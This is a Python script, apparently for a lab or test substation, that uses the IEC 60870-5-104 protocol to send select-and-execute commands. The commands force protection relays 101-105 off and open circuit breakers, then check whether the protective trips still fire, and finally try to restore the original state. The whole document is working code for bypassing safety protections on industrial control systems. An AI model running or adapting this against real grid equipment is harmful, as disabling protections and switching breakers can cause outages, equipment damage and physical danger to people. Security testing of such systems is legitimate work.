#!/usr/bin/env python3
import socket
import struct
import time

from substation_lib import IEC104Client

PROT = [101, 102, 103, 104, 105]
BRK = [1, 2, 3, 4, 5, 6, 7]
STRESS = [1, 2]


def _drain(c, t=1.5):
    c.sock.settimeout(t)
    start = time.time()
    while time.time() - start < t:
        try:
            r = c.recv_apdu()
        except socket.timeout:
            break
        if r is None:
            break
        if r[0] == "I":
            c._send_s()


def cmd(c, type_id, ioa, state):
    mask = 0x03 if type_id == 46 else 0x01
    for sel in (True, False):
        q = (0x80 if sel else 0x00) | (state & mask)
        asdu = bytes([type_id, 1, 6, 0]) + struct.pack("<H", c.ca)
        asdu += ioa.to_bytes(3, "little") + bytes([q])
        c._send_i(asdu)
        _drain(c)


def scalar(v):
    for k in ("float", "state", "spi"):
        if k in v:
            return v[k]
    return None


def snapshot(c):
    c.sock.settimeout(5.0)
    s = {}
    for o in c.general_interrogation():
        if o["ioa"] is not None:
            s[o["ioa"]] = scalar(o["value"])
    return s


def restore(c, base):
    for _ in range(4):
        st = snapshot(c)
        for b in BRK:
            if st.get(b) != base.get(b):
                cmd(c, 46, b, 2)
        for p in PROT:
            if st.get(p) != base.get(p):
                cmd(c, 45, p, 1)
        time.sleep(1.0)
        st = snapshot(c)
        if all(st.get(i) == base.get(i) for i in BRK + PROT):
            return True
    return False


def main():
    with IEC104Client() as c:
        base = snapshot(c)
        print(f"baseline  freq={base.get(201)}  prot={[base.get(i) for i in PROT]}")

        print("\nforcing protections 101-105 OFF")
        for p in PROT:
            cmd(c, 45, p, 0)
        st = snapshot(c)
        print(f"  prot now = {[st.get(i) for i in PROT]}")

        print(f"\nre-running the stress {STRESS} with protections OFF:")
        opened, auto = [], None
        for ioa in STRESS:
            cmd(c, 46, ioa, 1)
            opened.append(ioa)
            st = snapshot(c)
            extra = [b for b in BRK if b not in opened and st.get(b) != base.get(b)]
            print(f"  opened {opened}  freq={st.get(201)}  V={st.get(202)}/{st.get(203)}  "
                  f"prot={[st.get(i) for i in PROT]}")
            if extra:
                print(f"    AUTO-TRIP breakers: {extra}")
                auto = extra
                break

        print("\nverdict:")
        if auto:
            print(f"  breakers {auto} STILL auto-tripped with protections forced off")
            print("  -> 101-105 decoupled from the trip mechanism (cosmetic bypass)")
        else:
            print("  no auto-trip this time")
            print("  -> forcing 101-105 off suppressed the protective trip (functional bypass)")

        print("\nrestoring...")
        print("  restored" if restore(c, base) else "  NOT fully restored - run reset")


if __name__ == "__main__":
    main()
